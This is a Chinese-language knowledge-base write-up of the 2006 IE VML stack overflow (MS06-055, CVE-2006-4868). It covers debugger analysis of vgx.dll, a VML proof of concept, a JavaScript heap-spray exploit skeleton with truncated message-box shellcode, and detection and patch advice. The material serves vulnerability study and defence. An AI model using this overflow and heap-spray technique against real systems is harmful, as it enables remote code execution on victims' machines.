---
id: binary-pwn-browser-ie-ms06-055-vml-vgx-shadetype-text-stack-overflow-heapspray-0c0c0c0c
title: MS06-055 IE VML 栈溢出（CVE-2006-4868）：vgx.dll SHADETYPE_TEXT::TEXT 未限长复制 <v:fill method> 字符串覆盖返回地址，200×1MB 0x90 堆喷覆盖 0x0C0C0C0C 滑行执行 shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: ie-vml-vgx-shadetype-text-stack-overflow-heapspray
tags:
- pwn
- stack-overflow
- windows
- ie
- vml
- vgx
- heap-spray
- shellcode
- cve-2006-4868
cve:
- CVE-2006-4868
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1306
  verified_at: '2026-12-15T19:34:26+08:00'
  notes: 已对照原文全文及15张图核对：SHADETYPE_TEXT::TEXT(ushort const*,int) 地址 0x659D7B46、0x659D7B86 call 659D7AEA 逐字符无长度校验复制、0x659D7BD1 retn 8 返回 0C0C0C0C、EIP 0C0C0C1E 滑 nop 后弹 failwest 对话框、heap spray 200×1MB 0x90+nop(shellcode) 与 200MB=0x0C800000>0x0C0C0C0C、method 以 0x0C 填充覆盖返回地址、测试环境 Win2000SP4/IE 5.00.3700.1000/vgx.dll 5.0.3014.1003 均与原文一致；CVE-2006-4868/MS06-055/KB920922 对应关系正确；原文 0x2/0x4 节 vgx.dll 版本自相矛盾已在正文如实注明；未实机复现。
url: /docs/binary/pwn/browser/binary-pwn-browser-ie-ms06-055-vml-vgx-shadetype-text-stack-overflow-heapspray-0c0c0c0c/
draft: false
kb_aliases:
- MS06-055
- CVE-2006-4868
- IE VML 栈溢出
- vgx.dll SHADETYPE_TEXT::TEXT 溢出
- v:fill method 栈溢出
- VML heap spray
- 0x0C0C0C0C 堆喷
---

## 一句话结论

IE 解析 VML 时，`vgx.dll` 的 `SHADETYPE_TEXT::TEXT(ushort const *, int)` 把 `<v:fill method="...">` 属性字符串逐字符复制到栈缓冲区且不限制长度；在 method 里放超长字符串即可覆盖栈上返回地址。用大量 1MB、以 0x90（nop）填充并在末尾放 shellcode 的 JS 数组做 heap spray 占住 0x0C0C0C0C，再把返回地址覆盖为 0x0C0C0C0C，函数返回后 EIP 落到堆上滑过 nop 执行 shellcode（弹对话框）——经典的 IE VML 栈溢出 + heap spray 利用。

## 原理

- **触发面**：IE 5.0 起支持 HTML 内嵌 VML（`xmlns:v="urn:schemas-microsoft-com:vml"`，`v:rect`/`v:fill` 等元素），用文本方式描述矢量图形。`<v:fill method="QQQQ"/>` 的 method 值会传给 `vgx.dll` 的 `SHADETYPE_TEXT::TEXT(ushort const *, int)`（原文示例 vgx.dll 5.0.3014.1003 中地址 0x659D7B46）。
- **未限长复制**：函数序言 `push ebp; mov ebp, esp; sub esp, 210h`，参数来自 `[ebp+8]`/`[ebp+C]`。0x659D7B86 处 `call sub_659D7AEA` 把宽字符串逐字符复制到栈：循环 `mov word ptr [edi], dx; inc esi; inc edi; ...` 只判是否为空/结束，不做长度比较，0x659D7B86 之前的指令也没判长度。
- **溢出**：用多个 Q 填充 method 时，`QQQQ...` 被连续复制进栈缓冲并越过局部变量，最终覆盖函数的返回地址；算出复制起点到返回地址的距离即可用构造数据覆盖返回地址。
- **Heap spray**：JavaScript 侧连续申请 200 块 1MB 内存，每块以 nop 串（`"\u9090\u9090"` 自倍增到 1MB）填充、末尾部署 shellcode；200MB = 0x0C800000 > 0x0C0C0C0C，地址 0x0C0C0C0C 必然落在申请的某块内存里。
- **控制流**：用大量 0x0C 字节填充 method 缓冲区，使返回地址被覆盖为 0x0C0C0C0C。函数返回后跳去堆区 0x0C0C0C0C 取指，0x0C 字节和 0x90 一样对执行“无害”（如 `add byte ptr [eax], al`/nop，EIP 滑过），顺序滑完大量 nop 后 CPU 执行到 shellcode。
- **环境**：原文环境 Windows 2000 SP4 + OllyICE + IDA，IE 5.00.3700.1000、vgx.dll 5.0.3014.1003（0x4 节又写 vgx.dll 5.00.3700.1000，原文自身矛盾）；无 ASLR/DEP 时代固定地址可预测。
- **调试要点**：直接 Olly 加载 vgx.dll 下断再开 IE 不会断下（vgx.dll 由 IE 重新加载）；要先启动 IE（其加载 vgx.dll）再 Ctrl+G 到 0x659D7B46 下断，然后刷新/用 IE 打开页面才断下。调试 exploit 时程序会先终止（无弹框），需先让 OD 加载 IE 运行 POC，再在 0x659D7B46 下断后打开 exploit HTML。

## 触发条件

- 未打 MS06-055 补丁的 IE，受害者打开含 VML 与超长 `<v:fill method>` 属性的恶意 HTML。
- IE 允许 JavaScript 与 VML（默认）；能通过堆喷把 0x0C0C0C0C 地址占为可控内存且该处可执行（无 NX/DEP 或可绕过的环境）。
- method 字符串要足够长以覆盖返回地址，且其中字节不破坏前面的解析（用统一的 0x0C 填充）。

## 利用步骤

1. 最小 POC：`<v:rect style="width:44pt;height:44pt" fillcolor="black"><v:fill method="QQQQ"/></v:rect>`，IE 打开画出黑方块，确认 VML 被解析。
2. IDA 加载 vgx.dll 找 `SHADETYPE_TEXT::TEXT`（0x659D7B46）；Olly 启动 IE 后 Ctrl+G 定位 0x659D7B46 下断，刷新 POC 页面断下，F8 单步。
3. 单步执行过 0x659D7B86 的 `call sub_659D7AEA` 后，栈中出现 "QQQQ"（UNICODE），定位溢出发生在该调用；F7 跟入 659D7AEA 看逐字符复制循环无长度检查。
4. 用多个 Q 填充 method 重新测试，栈中大量 Q 连续出现，计算复制起点到返回地址距离。
5. Heap spray：`var nop="\u9090\u9090"; while(nop.length<=0x100000/2) nop+=nop;` 得 1MB nop 块，`for(i=0;i<200;i++) slide[i]=nop+shellcode;` 放 200 块（200MB 覆盖 0x0C0C0C0C）。
6. method 填大量 0x0C 字节覆盖返回地址为 0x0C0C0C0C，打开 exploit HTML：函数返回后跳 0x0C0C0C0C，滑过 nop 执行 shellcode，弹出 "failwest" 对话框。
7. 调试验证：OD 加载 IE 运行 POC → 0x659D7B46 下断 → 打开 exploit → F7 跟进 659D7AEA 见大量 0x0C 被复制 → 函数 `retn 8` 时返回地址栈内容为 0C0C0C0C → EIP=0C0C0C0C 在 nop 海洋滑行 → 进入 shellcode 弹框。

## PoC

最小触发（VML）：

```html
<html xmlns:v="urn:schemas-microsoft-com:vml">
<head><title>failwest</title></head>
<body>
<v:rect style="width:44pt;height:44pt" fillcolor="black">
  <v:fill method="QQQQ"/>
</v:rect>
</body>
</html>
```

Exploit 结构（原文，省略重复填充字符）：

```javascript
var shellcode = "\u68fc\u0a6a\u1e38\u6368...";  // 弹对话框 shellcode（\uXXXX 转义）
var nop = "\u9090\u9090";
while (nop.length <= 0x100000 / 2) { nop += nop; }   // 1MB nop 块
var slide = new Array();
for (var i = 0; i < 200; i++) { slide[i] = nop + shellcode; }  // 200×1MB heap spray
```

```html
<v:rect style="width:444pt;height:444pt" fillcolor="black">
  <v:fill method="<大量 0x0C 字节，覆盖返回地址为 0x0C0C0C0C>"/>
</v:rect>
```

原文验证：弹出标题/内容为 "failwest" 的对话框。

## 变体与关联

- 关联：[[binary-pwn-browser-ie-cve-2013-2551-vml-dashstyle-length-overflow-oob-rw-vftable-hijack]]（IE VML 另一处漏洞：dashstyle 长度溢出越界读写 + 虚表劫持）；同目录 IE 浏览器利用系列卡。
- 变体：返回地址可换其它可预测地址 + 对应跳板（如 jmp esp）；shellcode 可换下载执行/残废载荷；0x0C 填充字节可换其它可滑行字节（0x90、0x0C 等）。
- 边界：打 MS06-055 补丁后不再触发；DEP/NX 开启时堆上 shellcode 无法直接执行，需要 ret2libc/ROP；现代浏览器已不支持 VML。

## 检测与防御

- 检测：页面存在超长 `<v:fill method>` 属性（大量同值 0x0C 等控制字节）与 VML 命名空间；IE 进程异常跳转到 0x0C0C0C0C 等堆地址（heap spray 特征）；页面 JS 申请数百个 1MB 级数组并填充 nop 滑行。
- 防御：安装 MS06-055（KB920922）补丁；升级/停用旧版 IE；启用 DEP/ASLR；邮件与网关拦截异常 VML HTML；对超大重复填充的脚本做静态检测。
